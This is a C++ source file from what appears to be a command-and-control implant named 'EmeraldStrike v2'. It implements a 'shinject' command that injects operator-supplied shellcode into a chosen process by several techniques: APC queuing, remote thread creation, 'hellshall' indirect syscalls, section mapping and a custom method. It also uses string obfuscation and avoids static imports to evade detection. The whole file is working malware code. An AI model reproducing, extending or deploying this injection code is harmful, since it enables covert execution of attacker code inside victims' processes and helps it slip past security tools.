// EmeraldStrike v2 — shinject command (src/commands/cmd_shinject.cc)
//
// Wire (frozen, translator _CMD_SCHEMAS["shinject"]):
//   pid:int32 -> shellcode_data:b64 -> technique:string
// The agent parses IN ORDER. technique "" (empty) = build default = apc;
// "apc"/"crt" select the injection engine TU at runtime (both techniques
// are compiled unconditionally in v2 — see evasion/injection.h).

#include "config.h"
#ifdef INCLUDE_CMD_SHINJECT

#include "commands.h"
#include "common.h"
#include "evasion/injection.h"

// No-CRT decimal append: dst gets the decimal digits of v, returns the
// advanced pointer (v1 cmd_inject pattern — no sprintf under -nostdlib).
static char* _append_u32(char* p, DWORD v) {
    char tmp[16];
    int ti = 0;
    if (v == 0) { *p++ = '0'; return p; }
    while (v > 0) { tmp[ti++] = (char)('0' + (v % 10)); v /= 10; }
    for (int j = ti - 1; j >= 0; j--) *p++ = tmp[j];
    return p;
}

static VOID _append_str(char** p, const char* s) {
    while (*s) *(*p)++ = *s++;
}

// Technique label for responses (XSTR'd literal table, strcmp-free: indexed).
static const char* _tech_name(ES_INJECTION_TECHNIQUE t) {
    switch (t) {
    case ES_INJECT_APC:        return XSTR("apc");
    case ES_INJECT_CRT:        return XSTR("crt");
    case ES_INJECT_HELLSHALL:  return XSTR("hellshall");
    case ES_INJECT_SECTION:    return XSTR("section");
    case ES_INJECT_CUSTOM:     return XSTR("custom");
    default:                   return XSTR("unknown");
    }
}

VOID cmd_shinject(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    // Wire order is the contract: pid -> shellcode_data -> technique.
    DWORD pid = parser_int32(args);
    DWORD sc_len = 0;
    BYTE* sc = parser_bytes(args, &sc_len);
    DWORD tech_len = 0;
    char* technique = parser_string(args, &tech_len);

    if (pid == 0 || !sc || sc_len == 0) {
        package_add_string(inst, response, XSTR("Usage: shinject <pid> <shellcode> [apc|crt]"));
        response->is_error = TRUE;
        return;
    }

    // Resolve the technique string against xstr'd literals (strcmp per the
    // no-CRT discipline; es_strcmp is the agent's own loop). Empty = apc.
    // P4-B: hellshall/section/cascade/custom join the runtime selector.
    ES_INJECTION_TECHNIQUE tech = ES_INJECT_APC;
    if (technique && tech_len > 0) {
        if (es_strcmp(technique, XSTR("crt")) == 0) {
            tech = ES_INJECT_CRT;
        } else if (es_strcmp(technique, XSTR("hellshall")) == 0) {
            tech = ES_INJECT_HELLSHALL;
        } else if (es_strcmp(technique, XSTR("section")) == 0) {
            tech = ES_INJECT_SECTION;
        } else if (es_strcmp(technique, XSTR("custom")) == 0) {
            tech = ES_INJECT_CUSTOM;
        } else if (es_strcmp(technique, XSTR("cascade")) == 0) {
            package_add_string(inst, response,
                XSTR("cascade requires the spawn flow (suspended initial thread); use spawn"));
            response->is_error = TRUE;
            return;
        } else if (es_strcmp(technique, XSTR("apc")) != 0) {
            char errbuf[128] = {0};
            char* p = errbuf;
            _append_str(&p, "Unknown technique: '");
            // bounded copy — the wire string is not trusted (stack buffer)
            DWORD copy = tech_len < 64 ? tech_len : 64;
            for (DWORD i = 0; i < copy && technique[i]; i++) *p++ = technique[i];
            _append_str(&p, "' (expected apc, crt, hellshall, section or custom)");
            package_add_string(inst, response, errbuf);
            response->is_error = TRUE;
            return;
        }
    }

    // Open the target via the resolved Win32 pointer only (no static import).
    DWORD inject_step = 0;
    HANDLE hProcess = inst->Win32.OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) {
        char errbuf[128] = {0};
        char* p = errbuf;
        _append_str(&p, "OpenProcess(");
        p = _append_u32(p, pid);
        _append_str(&p, ") failed (technique ");
        _append_str(&p, _tech_name(tech));
        _append_str(&p, ")");
        package_add_string(inst, response, errbuf);
        response->is_error = TRUE;
        return;
    }

    HANDLE hThread = NULL;
    if (tech == ES_INJECT_APC) {
        hThread = inject_apc(inst, hProcess, sc, sc_len, &inject_step);
    } else if (tech == ES_INJECT_HELLSHALL) {
        hThread = inject_hellshall(inst, hProcess, sc, sc_len, &inject_step, FALSE);
    } else if (tech == ES_INJECT_SECTION) {
        hThread = inject_section(inst, hProcess, sc, sc_len, &inject_step);
    } else if (tech == ES_INJECT_CUSTOM) {
        hThread = inject_custom(inst, hProcess, sc, sc_len, &inject_step);
    } else {
        hThread = inject_crt(inst, hProcess, sc, sc_len, &inject_step);
    }
    BOOL ok = (hThread != NULL);

    if (ok) {
        char okbuf[96] = {0};
        char* op = okbuf;
        _append_str(&op, XSTR("Shellcode injected via "));
        _append_str(&op, _tech_name(tech));
        package_add_string(inst, response, okbuf);
    } else {
        char errbuf[128] = {0};
        char* p = errbuf;
        _append_str(&p, XSTR("Injection via "));
        _append_str(&p, _tech_name(tech));
        _append_str(&p, " failed at step ");
        p = _append_u32(p, inject_step);
        DWORD gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
        _append_str(&p, " GLE=");
        p = _append_u32(p, gle);
        package_add_string(inst, response, errbuf);
        response->is_error = TRUE;
    }

    if (hThread) inst->Win32.CloseHandle(hThread);
    inst->Win32.CloseHandle(hProcess);
}

#endif // INCLUDE_CMD_SHINJECT